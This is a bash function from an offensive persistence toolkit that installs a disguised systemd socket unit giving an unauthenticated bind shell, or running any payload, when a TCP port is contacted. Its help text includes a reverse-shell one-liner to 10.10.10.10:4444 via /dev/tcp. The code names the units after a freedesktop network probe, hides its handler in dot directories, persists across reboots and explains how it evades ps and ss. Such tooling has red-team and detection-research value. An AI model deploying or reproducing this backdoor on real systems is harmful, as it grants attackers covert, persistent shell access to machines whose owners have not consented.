setup_systemd_socket() {
	local default=0
	local custom=0
	local port=""
	local payload=""

	# systemd socket activation persistence.
	#
	# Creates a .socket unit that tells systemd (PID 1) to listen on a
	# TCP port. When a connection arrives, systemd spawns a companion
	# service that handles the connection. Until that moment, ZERO
	# processes exist — invisible to ps/top.
	#
	# Default mode: bind shell. Connecting to the port gives an
	# interactive root/user shell via socket-activated bash.
	#
	# Custom mode: any payload triggered by TCP connection.
	#
	# The listening socket is held by PID 1 (systemd), which is normal
	# for socket-activated services (cups.socket, ssh.socket, etc.).
	# ss/netstat shows the port owned by "systemd" — blends right in.
	#
	# Root: system-wide (any port).
	# Non-root: user-scope (ports > 1024 only).
	#
	# Cross-distro: all systems running systemd.
	#
	# MITRE: T1205 (Traffic Signaling) / T1543.002 (Systemd Service)

	usage_systemd_socket() {
		echo "Usage: ./panix.sh --systemd-socket [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default bind shell payload"
		echo "  --port <port>                      Specify listening port"
		echo "--custom                           Use custom payload (triggered by connection)"
		echo "  --port <port>                      Specify listening port"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (bind shell):"
				echo "sudo ./panix.sh --systemd-socket --default --port 1337"
				echo "  Connect: nc <target_ip> 1337"
				echo ""
				echo "--custom (reverse shell trigger):"
				echo "sudo ./panix.sh --systemd-socket --custom --port 1337 --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/4444 0>&1\" > /dev/null 2>&1 &'"
				echo "  Trigger: nc <target_ip> 1337 (connect and disconnect)"
				echo "  Shell arrives on attacker:4444"
				exit 0
				;;
			--help|-h )
				usage_systemd_socket
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-socket: $1"
				echo "Try './panix.sh --systemd-socket --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate dependencies
	# ================================================================

	if ! command -v systemctl &>/dev/null; then
		echo "[-] Error: systemctl not found. This module requires systemd."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if [[ -z "$port" ]]; then
		echo "[-] Error: --port must be specified."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	if ! [[ "$port" =~ ^[0-9]+$ ]] || [[ "$port" -lt 1 ]] || [[ "$port" -gt 65535 ]]; then
		echo "[-] Error: Invalid port number: $port (must be 1-65535)."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		# Bind shell — no additional args needed
		:
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --systemd-socket --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local unit_dir=""
	local unit_prefix="dbus-org.freedesktop.network1-probe"

	if check_root; then
		is_root=1
		unit_dir="/usr/local/lib/systemd/system"
	else
		unit_dir="${HOME}/.config/systemd/user"
		if [[ "$port" -lt 1024 ]]; then
			echo "[-] Error: Non-root users can only listen on ports > 1024."
			exit 1
		fi
	fi

	mkdir -p "$unit_dir"

	# Check if the port is already in use
	if command -v ss &>/dev/null; then
		if ss -tlnH 2>/dev/null | awk '{print $4}' | grep -qE ":${port}$"; then
			echo "[-] Error: Port ${port} is already in use."
			echo "    Check with: ss -tlnp | grep :${port}"
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Create handler script
	# ================================================================

	local payload_dir="/usr/local/lib/.panix"
	local handler_script="${payload_dir}/.socket-handler"

	if [[ $is_root -eq 0 ]]; then
		payload_dir="${HOME}/.local/lib/.panix"
		handler_script="${payload_dir}/.socket-handler"
	fi

	mkdir -p "$payload_dir"

	if [[ $default -eq 1 ]]; then
		# Bind shell: exec bash with socket as stdin/stdout/stderr
		# systemd passes the connected socket as fd 0/1/2 via
		# StandardInput=socket / StandardOutput=socket / StandardError=socket
		cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/bash
# Network connectivity probe handler
exec /bin/bash -i 2>&1
HANDLER_EOF
	else
		# Custom payload with rate limiting
		cat > "$handler_script" << HANDLER_EOF
#!/bin/bash
# Network connectivity probe handler

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

LOCKFILE="/tmp/.panix-socket.lock"
COOLDOWN=30

# Rate-limit: skip if triggered within COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE"

# Execute payload (KillMode=process in service ensures children survive)
${payload} # PANIX

exit 0
HANDLER_EOF
	fi

	chmod 0755 "$handler_script"
	echo "[+] Created handler script: $handler_script"

	# ================================================================
	# Step 2: Create the service template
	# ================================================================
	#
	# With Accept=yes, systemd creates a new service instance for each
	# incoming connection. The service name becomes a template:
	#   name@.service  →  name@<connection-id>.service per instance
	#
	# For bind shell: stdin/stdout/stderr are the connected socket.
	# For custom: oneshot + KillMode=process to keep children alive.

	local service_file="${unit_dir}/${unit_prefix}@.service"

	if [[ $default -eq 1 ]]; then
		cat > "$service_file" << SVCEOF
[Unit]
Description=Network Connectivity Probe Handler

[Service]
ExecStart=-${handler_script}
StandardInput=socket
StandardOutput=socket
StandardError=socket
SVCEOF
	else
		cat > "$service_file" << SVCEOF
[Unit]
Description=Network Connectivity Probe Handler

[Service]
Type=oneshot
ExecStart=${handler_script}
KillMode=process
SVCEOF
	fi

	chmod 0644 "$service_file"
	echo "[+] Created service template: $service_file"

	# ================================================================
	# Step 3: Create the socket unit
	# ================================================================
	#
	# Accept=yes: inetd-style — one service instance per connection.
	# The socket name determines the service template name:
	#   name.socket  →  name@.service
	#
	# WantedBy=sockets.target ensures the socket starts on boot.

	local socket_file="${unit_dir}/${unit_prefix}.socket"
	local wanted_by="sockets.target"

	cat > "$socket_file" << SOCKEOF
[Unit]
Description=Network Connectivity Probe Listener

[Socket]
ListenStream=${port}
Accept=yes

[Install]
WantedBy=${wanted_by}
SOCKEOF

	chmod 0644 "$socket_file"
	echo "[+] Created socket unit: $socket_file"

	# ================================================================
	# Step 4: Enable and start the socket unit
	# ================================================================

	if [[ $is_root -eq 1 ]]; then
		systemctl daemon-reload
		systemctl enable "${unit_prefix}.socket" &>/dev/null
		systemctl start "${unit_prefix}.socket" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.socket (system scope)"
	else
		systemctl --user daemon-reload
		systemctl --user enable "${unit_prefix}.socket" &>/dev/null
		systemctl --user start "${unit_prefix}.socket" &>/dev/null
		echo "[+] Enabled and started ${unit_prefix}.socket (user scope)"
	fi

	# Validate the socket unit is active
	local status_cmd="systemctl"
	if [[ $is_root -eq 0 ]]; then
		status_cmd="systemctl --user"
	fi

	if $status_cmd is-active "${unit_prefix}.socket" &>/dev/null; then
		echo "[+] Socket unit is active and listening on port ${port}."
	else
		echo "[!] Warning: Socket unit may not be active. Check with:"
		echo "    $status_cmd status ${unit_prefix}.socket"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd socket activation persistence established!"
	echo "[*] Socket unit:      $socket_file"
	echo "[*] Service template: $service_file"
	echo "[*] Handler script:   $handler_script"
	echo "[*] Listening port:   $port"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: BIND SHELL"
		echo "[*] Connect from attacker machine:"
		echo "      nc <target_ip> ${port}"
		echo "      ncat <target_ip> ${port}"
		echo "      socat - TCP:<target_ip>:${port}"
		echo ""
		echo "[*] Zero-process footprint — no process exists until connection."
		echo "[*] Each connection spawns an independent shell instance."
		echo "[*] Shell exits cleanly when attacker disconnects."
	else
		echo "[*] Mode: CUSTOM PAYLOAD (connection-triggered)"
		echo "[*] Trigger: any TCP connection to port ${port}"
		echo "[*]   e.g.: nc -z <target_ip> ${port}"
		echo "[*] Rate-limited to once per 30 seconds."
	fi

	echo ""
	echo "[*] Survives reboots (enabled via systemd sockets.target)."
	echo "[*] Socket is held by PID 1 (systemd) — normal for socket-activated services."
	echo "[*] ss -tlnp shows the port owned by 'systemd', blending with legitimate sockets."
	echo "[*] To verify: $status_cmd status ${unit_prefix}.socket"
	echo "[*] To verify listening: ss -tlnp | grep :${port}"
}
